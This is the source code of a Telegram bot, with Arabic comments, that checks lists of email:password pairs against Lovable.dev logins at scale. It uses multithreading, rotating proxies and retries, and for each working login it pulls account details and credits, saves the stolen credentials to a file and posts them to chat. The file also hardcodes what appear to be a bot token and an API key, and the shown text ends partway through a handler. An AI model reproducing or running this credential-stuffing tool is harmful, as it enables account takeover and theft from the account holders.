
import os
import sys
import time
import json
import re
import random
import string
import threading
import asyncio
import subprocess
from datetime import datetime
from collections import deque
from concurrent.futures import ThreadPoolExecutor

try:
    asyncio.get_event_loop()
except RuntimeError:
    asyncio.set_event_loop(asyncio.new_event_loop())


# ============================================================
#  تركيب المكتبات تلقائياً عند أول تشغيل
# ============================================================
def _install(pkg, imp=None):
    if imp is None:
        imp = pkg.replace("-", "_").lower()
    try:
        __import__(imp)
        return True
    except ImportError:
        try:
            subprocess.check_call(
                [sys.executable, "-m", "pip", "install", pkg, "-q", "--disable-pip-version-check"],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return True
        except Exception:
            return False


_install("pyTelegramBotAPI", "telebot")
_install("httpx", "httpx")

import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
import httpx


# ============================================================
#  الإعدادات العامة
# ============================================================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "7049002509:AAGdxYZoqI_PoZ5fGrNvk_IVAeoJ_hnknjM").strip()
OWNER_ID = os.environ.get("OWNER_ID", "5870967455").strip()

DEV_USERNAME = "S_V_S_1"
CHANNEL_URL = "https://t.me/anankfg"
RESULTS_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "Success.txt")

FIREBASE_KEY = "AIzaSyBQNjlw9Vp4tP4VVeANzyPJnqbG2wLbYPw"
LOGIN_URL = "https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword?key=" + FIREBASE_KEY
LOOKUP_URL = "https://identitytoolkit.googleapis.com/v1/accounts:lookup?key=" + FIREBASE_KEY
DASHBOARD_URL = "https://lovable.dev/dashboard"

if not BOT_TOKEN:
    print("ضع توكن البوت في متغير البيئة BOT_TOKEN قبل التشغيل.")
    sys.exit(1)

try:
    bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML", threaded=True)
except Exception as e:
    print("تعذّر إنشاء البوت: %s" % e)
    sys.exit(1)


# ============================================================
#  إعدادات قابلة للتغيير من الأزرار
# ============================================================
CFG_LOCK = threading.Lock()
CFG = {
    "threads": 50,          # عدد الثريدات (1-100)
    "delay": 0.0,           # تباطؤ اختياري بين كل فحص
    "notify_hits": True,    # إرسال كل حساب ناجح في الشات
    "save_file": True,      # حفظ النتائج في Success.txt
    "max_combos": 0,        # 0 = بلا حدود — يفحص الملف كامل حتى لو 100K سطر
}


def cfg(key):
    with CFG_LOCK:
        return CFG[key]


def cfg_set(key, value):
    with CFG_LOCK:
        CFG[key] = value


# ============================================================
#  رؤوس الطلبات (نفس أداة CLI بالحرف)
# ============================================================
BASE_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:150.0) Gecko/20100101 Firefox/150.0",
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br, zstd",
}

LOGIN_HEADERS = {
    "Host": "identitytoolkit.googleapis.com",
    "X-Client-Version": "Firefox/JsCore/11.10.0/FirebaseCore-web",
    "X-Firebase-Gmpid": "1:288002387414:web:231da37c38c486ca814877",
    "Content-Type": "application/json",
    "X-Firebase-Locale": "en-US",
    "Origin": "https://lovable.dev",
    "Sec-GPC": "1",
    "Sec-Fetch-Dest": "empty",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Site": "cross-site",
    "Priority": "u=4",
    "TE": "trailers",
}

LOOKUP_HEADERS = dict(LOGIN_HEADERS)

DASHBOARD_HEADERS = {
    "Host": "lovable.dev",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Sec-GPC": "1",
    "Referer": "https://lovable.dev/login",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-User": "?1",
    "Priority": "u=0, i",
    "TE": "trailers",
}

MEMBERSHIP_HEADERS = {
    "Host": "api.lovable.dev",
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Referer": "https://lovable.dev/",
    "X-Client-Git-SHA": "9e580789576e79533c73609219fec4f72063eee4",
    "Content-Type": "application/json",
    "Origin": "https://lovable.dev",
    "Sec-GPC": "1",
    "Connection": "keep-alive",
    "Sec-Fetch-Dest": "empty",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Site": "same-site",
    "Priority": "u=4",
}


def make_client(proxy=None):
    """توافق مع كل إصدارات httpx (proxy / proxies)."""
    base = {"timeout": 30.0, "follow_redirects": True, "headers": dict(BASE_HEADERS)}
    if not proxy:
        return httpx.Client(**base)
    for key in ("proxy", "proxies"):
        try:
            return httpx.Client(**dict(base, **{key: proxy}))
        except TypeError:
            continue
    return httpx.Client(**base)


# ============================================================
#  البروكسيات
# ============================================================
PROXY_LOCK = threading.Lock()
PROXY_POOL = []
PROXY_BAD = set()
PROXY_INUSE = set()
PROXY_INDEX = 0


def parse_proxy(line):
    line = (line or "").strip()
    if not line or line.startswith("#"):
        return None
    if line.startswith(("http://", "https://", "socks4://", "socks5://")):
        return line
    p = line.split(":")
    if len(p) == 4:
        return "http://%s:%s@%s:%s" % (p[2], p[3], p[0], p[1])
    if len(p) == 2:
        return "http://%s:%s" % (p[0], p[1])
    if "@" in line:
        return "http://" + line
    return None


def load_proxies(text):
    out = []
    for ln in (text or "").splitlines():
        p = parse_proxy(ln)
        if p:
            out.append(p)
    return list(dict.fromkeys(out))


def pick_proxy():
    global PROXY_INDEX
    with PROXY_LOCK:
        if not PROXY_POOL:
            return None
        good = [p for p in PROXY_POOL if p not in PROXY_BAD]
        if not good:
            return None
        p = good[PROXY_INDEX % len(good)]
        PROXY_INDEX += 1
        PROXY_INUSE.add(p)
        return p


def release_proxy(p):
    if not p:
        return
    with PROXY_LOCK:
        PROXY_INUSE.discard(p)


def mark_bad_proxy(p):
    if not p:
        return
    with PROXY_LOCK:
        PROXY_BAD.add(p)


def test_one_proxy(p):
    try:
        with make_client(p) as c:
            r = c.get("https://api.ipify.org?format=json", timeout=12)
            return p, (r.status_code == 200)
    except Exception:
        return p, False


# ============================================================
#  الإحصائيات
# ============================================================
def human_int(n):
    try:
        return "{:,}".format(int(n))
    except Exception:
        return str(n)


def human_dur(sec):
    sec = int(max(0, sec))
    h, m, s = sec // 3600, (sec % 3600) // 60, sec % 60
    if h:
        return "%dس %02dد" % (h, m)
    if m:
        return "%dد %02dث" % (m, s)
    return "%dث" % s


def esc(t):
    if t is None:
        return ""
    return str(t).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


class Job(object):
    """مهمة فحص واحدة."""

    def __init__(self, chat_id, combos, title="فحص ملف"):
        self.chat_id = chat_id
        self.combos = list(combos)
        self.title = title
        self.total = len(self.combos)
        self.idx = 0
        self.checked = 0
        self.hits = 0
        self.fails = 0
        self.retries = 0
        self.errors = 0
        self.active = 0
        self.started = time.time()
        self.finished = None
        self.stop = threading.Event()
        self.pause = threading.Event()
        self.lock = threading.Lock()
        self.recent = deque(maxlen=10000)
        self.retry_q = deque()
        self.attempts = {}
        self.msg_id = None
        self.hit_rows = []

    def next_combo(self):
        with self.lock:
            while self.retry_q:
                return self.retry_q.popleft()
            if self.idx >= len(self.combos):
                return None
            c = self.combos[self.idx]
            self.idx += 1
            return c

    def again(self, combo):
        """إعادة الكومبو اللي رجع retry (بحد أقصى محاولتين زيادة)."""
        with self.lock:
            n = self.attempts.get(combo, 0)
            if n < 2:
                self.attempts[combo] = n + 1
                self.retry_q.append(combo)
                return True
            return False

    def bump(self, kind):
        with self.lock:
            if kind == "hit":
                self.hits += 1
            elif kind == "fail":
                self.fails += 1
            elif kind == "retry":
                self.retries += 1
            else:
                self.errors += 1
            if kind in ("hit", "fail", "error"):
                self.checked += 1
                self.recent.append(time.time())

    def cpm(self):
        """عدد الفحوصات في آخر 60 ثانية (يتظبّط على أي حجم)."""
        with self.lock:
            if len(self.recent) < 2:
                return 0
            now = time.time()
            n = 0
            for t in reversed(self.recent):
                if now - t > 60:
                    break
                n += 1
            return n

    def elapsed(self):
        end = self.finished or time.time()
        return max(0.0, end - self.started)

    def eta(self):
        done = self.checked
        if done < 3 or self.stop.is_set():
            return "-"
        speed = done / max(1e-6, self.elapsed())
        left = max(0, self.total - done)
        return human_dur(left / speed) if speed > 0 else "-"


JOB_LOCK = threading.Lock()
CURRENT_JOB = None


def get_job(chat_id):
    """يرجّع المهمة وهي شغّالة أو وسط الإيقاف (لحد ما تقفل نهائياً)."""
    with JOB_LOCK:
        j = CURRENT_JOB
        if j and j.chat_id == chat_id and j.finished is None:
            return j
        return None


def running_anywhere():
    """صحيح طول ما فيه ثريدات لسا ما خلّصت — حتى لو ضغطت إيقاف."""
    with JOB_LOCK:
        j = CURRENT_JOB
        return bool(j and j.finished is None)


# ============================================================
#  محرّك الفحص (منطق CLI نفسه)
# ============================================================
def decode_created_at(ts):
    try:
        return datetime.fromtimestamp(int(ts) / 1000).strftime("%Y-%m-%d")
    except Exception:
        return "غير معروف"


def check_account(combo, proxy=None, stop=None):
    """فحص حساب واحد وإرجاع نتيجة موحّدة. stop = Event للإيقاف السريع."""
    res = {
        "status": "error", "combo": combo, "email": "", "password": "",
        "name": "", "username": "", "member": "", "credits": "",
        "billing": "", "created": "", "verified": "", "wid": "", "reason": "",
    }
    if ":" not in combo:
        res["reason"] = "صيغة غير صحيحة"
        return res
    email, password = combo.split(":", 1)
    email = email.strip()
    password = password.strip()
    res["email"], res["password"] = email, password

    def aborted():
        res["status"] = "aborted"
        res["reason"] = "تم الإيقاف"
        return res

    try:
        with make_client(proxy) as client:
            # ---------- 1) تسجيل الدخول ----------
            if stop is not None and stop.is_set():
                return aborted()
            payload = {
                "returnSecureToken": True,
                "email": email,
                "password": password,
                "clientType": "CLIENT_TYPE_WEB",
            }
            r = client.post(LOGIN_URL, json=payload, headers=LOGIN_HEADERS)
            try:
                data = r.json()
            except Exception:
                data = {}

            if r.status_code == 400 or "error" in data:
                msg = ((data.get("error") or {}).get("message") or "").upper()
                if any(k in msg for k in ("INVALID_LOGIN_CREDENTIALS", "INVALID_EMAIL",
                                          "EMAIL_NOT_FOUND", "INVALID_PASSWORD", "USER_NOT_FOUND")):
                    res["status"] = "fail"
                    res["reason"] = "بيانات خاطئة"
                    return res
                if "USER_DISABLED" in msg:
                    res["status"] = "fail"
                    res["reason"] = "الحساب معطّل"
                    return res
                if "TOO_MANY_ATTEMPTS" in msg:
                    res["status"] = "retry"
                    res["reason"] = "حد المحاولات"
                    return res
                res["status"] = "retry"
                res["reason"] = msg or ("HTTP %s" % r.status_code)
                return res

            if "localId" not in data or "idToken" not in data:
                res["reason"] = "رد غير متوقع"
                return res

            id_token = data.get("idToken", "")
            res["status"] = "hit"

            # ---------- 2) بيانات الحساب ----------
            if stop is not None and stop.is_set():
                return aborted()
            try:
                lk = client.post(LOOKUP_URL, json={"idToken": id_token}, headers=LOOKUP_HEADERS)
                lj = lk.json()
                users = lj.get("users") or []
                if users:
                    u = users[0]
                    res["name"] = u.get("displayName") or "-"
                    res["verified"] = "نعم" if u.get("emailVerified") else "لا"
                    res["created"] = decode_created_at(u.get("createdAt", "0"))
            except Exception:
                pass

            # ---------- 3) لوحة التحكم (Workspace) ----------
            if stop is not None and stop.is_set():
                return aborted()
            wid = None
            try:
                dr = client.get(DASHBOARD_URL, headers=DASHBOARD_HEADERS)
                m = re.search(r'workspaces\\":\[\{\\"id\\":\\"([^"]+)\\"', dr.text)
                if m:
                    wid = m.group(1)
            except Exception:
                pass
            res["wid"] = wid or ""

            # ---------- 4) العضوية والكريديت ----------
            if stop is not None and stop.is_set():
                return aborted()
            if wid:
                try:
                    url = "https://api.lovable.dev/workspaces/%s/memberships/search?status=active&limit=1" % wid
                    hh = dict(MEMBERSHIP_HEADERS)
                    hh["Authorization"] = "Bearer " + id_token
                    mr = client.get(url, headers=hh)
                    mj = mr.json()
                    members = mj.get("members") or []
                    if members:
                        mem = members[0]
                        res["username"] = mem.get("username") or "-"
                        is_mem = mj.get("is_member", False)
                        res["member"] = "نعم" if is_mem else "لا"
                        res["credits"] = str(mem.get("total_credits_used", 0))
                        res["billing"] = str(mem.get("total_credits_used_in_billing_period", 0))
                except Exception:
                    pass

            return res

    except httpx.TimeoutException:
        res["status"] = "retry"
        res["reason"] = "انتهاء المهلة"
        return res
    except Exception as e:
        res["status"] = "error"
        res["reason"] = str(e)[:120]
        return res


def success_line(r):
    return ("{combo} | displayName: {name} | Username: {user} | is_member: {mem} | "
            "emailVerified: {ver} | memberSince: {cr} | Total credits: {tc} | "
            "Billing credits: {bc} | Coded By @S_V_S_1 ||").format(
        combo=r.get("combo", ""), name=r.get("name", "-"), user=r.get("username", "-"),
        mem=r.get("member", "-"), ver=r.get("verified", "-"), cr=r.get("created", "-"),
        tc=r.get("credits", "-"), bc=r.get("billing", "-"))


def save_hit(r):
    with JOB_LOCK:
        try:
            with open(RESULTS_FILE, "a", encoding="utf-8") as f:
                f.write(success_line(r) + "\n\n")
        except Exception:
            pass


# ============================================================
#  رسائل تلجرام
# ============================================================
def hit_card(r):
    lines = [
        "✅ <b>حساب ناجح</b>",
        "",
        "📧 <b>الإيميل:</b> <code>%s</code>" % esc(r.get("email")),
        "🔑 <b>كلمة المرور:</b> <code>%s</code>" % esc(r.get("password")),
        "👤 <b>الاسم:</b> %s" % esc(r.get("name") or "-"),
    ]
    if r.get("username") and r.get("username") != "-":
        lines.append("🅰️ <b>اسم المستخدم:</b> %s" % esc(r.get("username")))
    if r.get("member"):
        lines.append("💳 <b>عضو مدفوع:</b> %s" % esc(r.get("member")))
    if r.get("credits"):
        lines.append("💠 <b>الكريديت:</b> %s" % esc(r.get("credits")))
    if r.get("billing"):
        lines.append("📊 <b>كريديت الفاتورة:</b> %s" % esc(r.get("billing")))
    lines.append("📅 <b>منذ:</b> %s" % esc(r.get("created") or "-"))
    lines.append("✅ <b>موثّق:</b> %s" % esc(r.get("verified") or "-"))
    if r.get("wid"):
        lines.append("🆔 <b>Workspace:</b> <code>%s</code>" % esc(r.get("wid")))
    lines.append("")
    lines.append("👑 @S_V_S_1")
    return "\n".join(lines)


def progress_text(job):
    with job.lock:
        checked, total = job.checked, job.total
        hits, fails, retries, errors = job.hits, job.fails, job.retries, job.errors
        active = job.active
    speed = checked / max(1e-6, job.elapsed())
    pct = (checked / total * 100.0) if total else 0.0
    bar_len = 12
    filled = int(round(bar_len * pct / 100.0))
    bar = "█" * filled + "░" * (bar_len - filled)
    if job.stop.is_set():
        state = "⏹ جاري الإيقاف… (ينتظر الطلبات الحالية)"
    elif job.pause.is_set():
        state = "⏸ متوقف مؤقتاً"
    else:
        state = "⚡ يعمل"
    proxy_txt = "%d" % len([p for p in PROXY_POOL if p not in PROXY_BAD]) if PROXY_POOL else "بدون"
    return (
        "🔎 <b>%s</b> — %s\n\n"
        "<code>%s</code> %.1f%%\n\n"
        "📦 <b>الإجمالي:</b> %s\n"
        "🔁 <b>تم الفحص:</b> %s\n"
        "✅ <b>ناجح:</b> %s\n"
        "❌ <b>خاطئ:</b> %s\n"
        "♻️ <b>إعادة:</b> %s\n"
        "⚠️ <b>أخطاء:</b> %s\n\n"
        "⚡ <b>السرعة:</b> %.1f/ثانية · %s/دقيقة\n"
        "🧵 <b>الثريدات:</b> %d\n"
        "🌐 <b>بروكسيات:</b> %s\n"
        "⏱ <b>الوقت:</b> %s · <b>المتبقي:</b> %s"
    ) % (
        esc(job.title), state, bar, pct,
        human_int(total), human_int(checked), human_int(hits), human_int(fails),
        human_int(retries), human_int(errors),
        speed, human_int(job.cpm()), active, proxy_txt,
        human_dur(job.elapsed()), job.eta(),
    )


def summary_text(job):
    with job.lock:
        checked, total = job.checked, job.total
        hits, fails, retries, errors = job.hits, job.fails, job.retries, job.errors
    ok = (hits / checked * 100.0) if checked else 0.0
    head = "⏹ <b>تم إيقاف الفحص</b>" if job.stop.is_set() else "🎯 <b>انتهى الفحص</b>"
    return (
        "%s\n\n"
        "📦 <b>الإجمالي:</b> %s\n"
        "🔁 <b>تم الفحص:</b> %s\n"
        "✅ <b>ناجح:</b> %s\n"
        "❌ <b>خاطئ:</b> %s\n"
        "♻️ <b>إعادة:</b> %s\n"
        "⚠️ <b>أخطاء:</b> %s\n"
        "📈 <b>نسبة النجاح:</b> %.2f%%\n"
        "⏱ <b>المدة:</b> %s\n\n"
        "👑 @S_V_S_1"
    ) % (head, human_int(total), human_int(checked), human_int(hits), human_int(fails),
         human_int(retries), human_int(errors), ok, human_dur(job.elapsed()))


def kb(rows):
    m = InlineKeyboardMarkup()
    for row in rows:
        m.row(*[InlineKeyboardButton(text=t, callback_data=d) for t, d in row])
    return m


def main_menu():
    return kb([
        [("🚀 بدء الفحص", "start"), ("📁 رفع ملف كومبوهات", "upload")],
        [("⚡ فحص فردي", "single"), ("🔢 فحص تلقائي", "auto")],
        [("🌐 البروكسيات", "proxy"), ("⚙️ الإعدادات", "settings")],
        [("📊 الإحصائيات", "stats"), ("📤 تصدير النتائج", "export")],
        [("👨‍💻 المطور", "dev"), ("📢 القناة", "channel")],
    ])


def back_menu():
    return kb([[("🔙 القائمة الرئيسية", "home")]])


def running_menu():
    return kb([
        [("⏸ إيقاف مؤقت", "pause"), ("▶️ استئناف", "resume")],
        [("⏹ إيقاف نهائي", "stop"), ("🔄 تحديث", "refresh")],
    ])


def settings_menu():
    th = cfg("threads")
    dl = cfg("delay")
    nt = "مفتوح ✅" if cfg("notify_hits") else "مغلق ❌"
    sv = "مفتوح ✅" if cfg("save_file") else "مغلق ❌"
    return kb([
        [("🧵 5", "th:5"), ("🧵 10", "th:10"), ("🧵 25", "th:25")],
        [("🧵 50", "th:50"), ("🧵 75", "th:75"), ("🧵 100", "th:100")],
        [("⏱ 0 ثانية", "dl:0"), ("⏱ 0.3 ثانية", "dl:0.3"), ("⏱ 0.8 ثانية", "dl:0.8")],
        [("🔔 إشعارات النتائج: %s" % nt, "tg:notify")],
        [("💾 حفظ في ملف: %s" % sv, "tg:save")],
        [("🗑 تصفير الإحصائيات", "stats_reset")],
        [("🔙 القائمة الرئيسية", "home")],
    ])


def settings_text():
    return (
        "⚙️ <b>الإعدادات</b>\n\n"
        "🧵 <b>عدد الثريدات:</b> %d  (كل ما زاد أسرع — بس يحرق البروكسي أسرع)\n"
        "⏱ <b>تباطؤ بين الفحوصات:</b> %.1f ثانية\n"
        "🔔 <b>إرسال كل حساب ناجح:</b> %s\n"
        "💾 <b>حفظ النتائج في الملف:</b> %s\n\n"
        "اختر من الأزرار تحت 👇"
    ) % (cfg("threads"), cfg("delay"),
         "مفتوح" if cfg("notify_hits") else "مغلق",
         "مفتوح" if cfg("save_file") else "مغلق")


def proxy_menu():
    return kb([
        [("📤 رفع ملف بروكسيات", "proxy_upload")],
        [("🧪 اختبار البروكسيات", "proxy_test")],
        [("🗑 مسح البروكسيات", "proxy_clear")],
        [("🔙 القائمة الرئيسية", "home")],
    ])


def proxy_text():
    total = len(PROXY_POOL)
    bad = len(PROXY_BAD)
    return (
        "🌐 <b>البروكسيات</b>\n\n"
        "📦 <b>المحمّلة:</b> %d\n"
        "✅ <b>الصالحة:</b> %d\n"
        "⛔ <b>المستبعدة:</b> %d\n\n"
        "الصيغ المدعومة:\n"
        "<code>ip:port</code>\n"
        "<code>ip:port:user:pass</code>\n"
        "<code>http://user:pass@ip:port</code>\n\n"
        "ارفع ملف .txt فيه بروكسي في كل سطر 👇"
    ) % (total, max(0, total - bad), bad)


def menu_text(uid):
    return (
        "👋 <b>أهلاً بك</b>\n\n"
        "بوت فحص حسابات <b>Lovable.dev</b> — نسخة التلجرام بأزرار تحكم كاملة.\n\n"
        "🔎 يفحص ملف كومبوهات <code>email:password</code> على تسجيل الدخول،\n"
        "ويسحب من الحساب الشغّال: الاسم · اليوزر · العضوية · الكريديت · تاريخ الانضمام · Workspace.\n\n"
        "🧵 تشغيل متوازي حقيقي (حتى 100 ثريد) + تدوير بروكسيات + إيقاف مؤقت/نهائي.\n\n"
        "⚙️ <b>الإعدادات الحالية:</b> %d ثريد · تباطؤ %.1f ث · بروكسيات: %s\n\n"
        "اختر من الأزرار 👇"
    ) % (cfg("threads"), cfg("delay"), ("%d" % len(PROXY_POOL)) if PROXY_POOL else "بدون")


HELP_TEXT = (
    "📖 <b>دليل الاستخدام</b>\n\n"
    "1️⃣ اضغط <b>📁 رفع ملف كومبوهات</b> وابعت ملف .txt فيه سطر لكل حساب:\n"
    "<code>email:password</code>\n\n"
    "2️⃣ لو عندك بروكسيات: <b>🌐 البروكسيات</b> ← ارفع ملف .txt\n\n"
    "3️⃣ اضبط <b>⚙️ الإعدادات</b> (عدد الثريدات / التباطؤ / الإشعارات)\n\n"
    "4️⃣ اضغط <b>🚀 بدء الفحص</b> — يطلع لك زر تحديث حي + إيقاف مؤقت + إيقاف نهائي\n\n"
    "5️⃣ <b>📤 تصدير النتائج</b> يبعتلك ملف النتائج كامل\n\n"
    "⚡ <b>السرعة المتوقعة</b> (بدون بروكسي ميت):\n"
    "• 10 ثريد ≈ 150–250 فحص/دقيقة\n"
    "• 50 ثريد ≈ 500–800 فحص/دقيقة\n"
    "• 100 ثريد أسرع بس يحرق البروكسي أسرع\n\n"
    "⚠️ لو صار حد طلبات (429) الفحص بيتمهّل تلقائياً — هذا طبيعي."
)


# ============================================================
#  تشغيل المهمة
# ============================================================
def start_job(chat_id, combos, title):
    global CURRENT_JOB
    if running_anywhere():
        bot.send_message(chat_id, "⚠️ يوجد فحص شغّال بالفعل — أوقفه أول أو انتظره يخلص.")
        return
    combos = [c.strip() for c in combos if c.strip() and ":" in c.strip()]
    limit = cfg("max_combos")
    if limit and len(combos) > limit:     # 0 = بلا حدود
        bot.send_message(chat_id, "⚠️ الملف فيه %s سطر — بيفحص أول %s بس (حد الدفعة)."
                         % (human_int(len(combos)), human_int(limit)))
        combos = combos[:limit]
    if not combos:
        bot.send_message(chat_id, "❌ ما فيه كومبوهات صالحة (لازم كل سطر يكون email:password).")
        return

    job = Job(chat_id, combos, title)
    with JOB_LOCK:
        CURRENT_JOB = job

    try:
        msg = bot.send_message(chat_id, progress_text(job),
                               reply_markup=running_menu(), disable_web_page_preview=True)
        job.msg_id = msg.message_id
    except Exception:
        job.msg_id = None

    workers = max(1, min(cfg("threads"), job.total))
    for _ in range(workers):
        t = threading.Thread(target=worker_loop, args=(job,))
        t.daemon = True
        t.start()

    ctl = threading.Thread(target=controller, args=(job,))
    ctl.daemon = True
    ctl.start()


def worker_loop(job):
    while not job.stop.is_set():
        if job.pause.is_set():
            time.sleep(0.25)
            continue
        combo = job.next_combo()
        if combo is None:
            return
        with job.lock:
            job.active += 1
        proxy = pick_proxy()
        try:
            r = check_account(combo, proxy, job.stop)
        except Exception as e:
            r = {"status": "error", "combo": combo, "reason": str(e)[:100],
                 "email": combo.split(":", 1)[0], "password": ""}
        finally:
            release_proxy(proxy)
            with job.lock:
                job.active -= 1

        st = r.get("status")
        if st == "aborted":
            return
        if st == "hit":
            job.bump("hit")
            if cfg("save_file"):
                save_hit(r)
            if cfg("notify_hits"):
                try:
                    bot.send_message(job.chat_id, hit_card(r), disable_web_page_preview=True)
                except Exception:
                    pass
        elif st == "fail":
            job.bump("fail")
        elif st == "retry":
            job.bump("retry")
            if not job.again(combo):
                job.bump("error")   # ما بقي محاولات — ينحسب خطأ بدل ما يضيع
        else:
            job.bump("error")

        d = cfg("delay")
        if d > 0 and not job.stop.is_set():
            time.sleep(d)


def controller(job):
    """يحدّث رسالة التقدّم كل 3 ثواني، ثم يرسل الملخص."""
    while True:
        # خلص الكل؟
        if job.idx >= job.total and not job.retry_q and job.active == 0:
            break
        # انضغط إيقاف؟ ننتظر الثريدات اللي لسا وسط الطلب وبعدها نقفل
        if job.stop.is_set() and job.active == 0:
            break
        time.sleep(3)
        try:
            if job.msg_id:
                bot.edit_message_text(progress_text(job), chat_id=job.chat_id,
                                      message_id=job.msg_id, reply_markup=running_menu(),
                                      disable_web_page_preview=True)
        except Exception:
            pass
    job.finished = time.time()
    try:
        bot.send_message(job.chat_id, summary_text(job),
                         reply_markup=kb([
                             [("📤 تصدير النتائج", "export"), ("🔄 فحص جديد", "start")],
                             [("🔙 القائمة الرئيسية", "home")],
                         ]), disable_web_page_preview=True)
    except Exception:
        pass
    if job.msg_id:
        try:
            bot.edit_message_reply_markup(chat_id=job.chat_id, message_id=job.msg_id,
                                          reply_markup=None)
        except Exception:
            pass


def read_combos_file(path):
    out = []
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line and ":" in line and not line.startswith("#"):
                    out.append(line)
    except Exception:
        pass
    return out


# ============================================================
#  حالات المحادثة + التحميلات
# ============================================================
STATE = {}
STATE_LOCK = threading.Lock()
TMP_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "tmp_files")


def set_state(chat_id, st):
    with STATE_LOCK:
        STATE[chat_id] = st


def get_state(chat_id):
    with STATE_LOCK:
        return STATE.get(chat_id)


def clear_state(chat_id):
    with STATE_LOCK:
        STATE.pop(chat_id, None)


def allowed(uid):
    if not OWNER_ID:
        return True
    return str(uid) == str(OWNER_ID)


def download_doc(msg):
    try:
        os.makedirs(TMP_DIR, exist_ok=True)
        info = bot.get_file(msg.document.file_id)
        safe = os.path.basename(msg.document.file_name or "file.txt").replace("/", "_") or "file.txt"
        path = os.path.join(TMP_DIR, "upload_%d_%s" % (msg.message_id, safe))
        # تنزيل متدفّق — يتحمّل ملفات كبيرة (100K سطر وأكثر) بدون ما يبلع الرام
        with open(path, "wb") as f:
            bot.download_file(info.file_path, f)
        return path
    except Exception as e:
        bot.reply_to(msg, "❌ تعذّر تنزيل الملف: %s" % esc(str(e)[:100]))
        return None


# ============================================================
#  الأوامر
# ============================================================
@bot.message_handler(commands=["start"])
def cmd_start(message):
    if not allowed(message.from_user.id):
        return
    clear_state(message.chat.id)
    name = message.from_user.first_name or ""
    text = menu_text(message.from_user.id)
    if name:
        text = "👋 أهلاً <b>%s</b>\n\n" % esc(name) + text.split("\n\n", 1)[-1]
    try:
        bot.send_message(message.chat.id, text, reply_markup=main_menu(),
                         disable_web_page_preview=True)
    except Exception:
        bot.send_message(message.chat.id, "أهلاً بك 👋", reply_markup=main_menu())


@bot.message_handler(commands=["help"])
def cmd_help(message):
    if not allowed(message.from_user.id):
        return
    bot.send_message(message.chat.id, HELP_TEXT, reply_markup=back_menu(),
                     disable_web_page_preview=True)


@bot.message_handler(commands=["stats"])
def cmd_stats(message):
    if not allowed(message.from_user.id):
        return
    bot.send_message(message.chat.id, stats_text(message.chat.id), reply_markup=back_menu())


def stats_text(chat_id):
    job = get_job(chat_id)
    with JOB_LOCK:
        last = CURRENT_JOB
    if job:
        return progress_text(job)
    if last and last.chat_id == chat_id:
        return summary_text(last)
    return ("📊 <b>الإحصائيات</b>\n\n"
            "ما فيه فحص شغّال حالياً.\n"
            "📦 الكومبوهات: %d\n🌐 البروكسيات: %d\n🧵 الثريدات: %d"
            % (0, len(PROXY_POOL), cfg("threads")))


# ============================================================
#  الأزرار
# ============================================================
@bot.callback_query_handler(func=lambda c: True)
def on_callback(call):
    try:
        bot.answer_callback_query(call.id)
    except Exception:
        pass
    if not allowed(call.from_user.id):
        return
    chat_id = call.message.chat.id
    data = call.data or ""

    def edit(text, markup=None):
        try:
            bot.edit_message_text(text, chat_id=chat_id, message_id=call.message.message_id,
                                  reply_markup=markup, disable_web_page_preview=True)
        except Exception:
            try:
                bot.send_message(chat_id, text, reply_markup=markup, disable_web_page_preview=True)
            except Exception:
                pass

    if data == "home":
        clear_state(chat_id)
        edit(menu_text(call.from_user.id), main_menu())

    elif data == "start":
        job = get_job(chat_id)
        if job:
            edit(progress_text(job), running_menu())
            return
        set_state(chat_id, "await_combos")
        edit("📁 <b>ارفع ملف الكومبوهات</b>\n\n"
             "ابعت الملف الآن كـ <b>Document</b> (‎.txt‎) — كل سطر:\n"
             "<code>email:password</code>\n\n"
             "أو اكتب الأمر /cancel للإلغاء.", back_menu())

    elif data == "upload":
        set_state(chat_id, "await_combos")
        edit("📁 ارفع ملف الكومبوهات الآن (‎.txt‎)\n\nكل سطر: <code>email:password</code>",
             back_menu())

    elif data == "single":
        set_state(chat_id, "await_single")
        edit("⚡ <b>فحص فردي</b>\n\nابعت الحساب بهذا الشكل:\n"
             "<code>email:password</code>\n\nالأمر /cancel للإلغاء.", back_menu())

    elif data == "auto":
        set_state(chat_id, "await_auto")
        edit("🔢 <b>فحص تلقائي</b>\n\nابعت عدد الكومبوهات اللي تبي تولّدها (مثال: 100).\n"
             "بيولّد إيميلات عشوائية ويفحصها — الطريقة نفسها.", back_menu())

    elif data == "settings":
        edit(settings_text(), settings_menu())

    elif data.startswith("th:"):
        try:
            n = int(data.split(":")[1])
            cfg_set("threads", max(1, min(100, n)))
        except Exception:
            pass
        edit(settings_text(), settings_menu())

    elif data.startswith("dl:"):
        try:
            cfg_set("delay", float(data.split(":")[1]))
        except Exception:
            pass
        edit(settings_text(), settings_menu())

    elif data.startswith("tg:"):
        key = data.split(":")[1]
        if key == "notify":
            cfg_set("notify_hits", not cfg("notify_hits"))
        elif key == "save":
            cfg_set("save_file", not cfg("save_file"))
        edit(settings_text(), settings_menu())

    elif data == "stats_reset":
        with JOB_LOCK:
            global CURRENT_JOB
            if CURRENT_JOB and CURRENT_JOB.finished is not None:
                CURRENT_JOB = None
        edit("🗑 تم تصفير الإحصائيات.\n\n" + settings_text(), settings_menu())

    elif data == "proxy":
        edit(proxy_text(), proxy_menu())

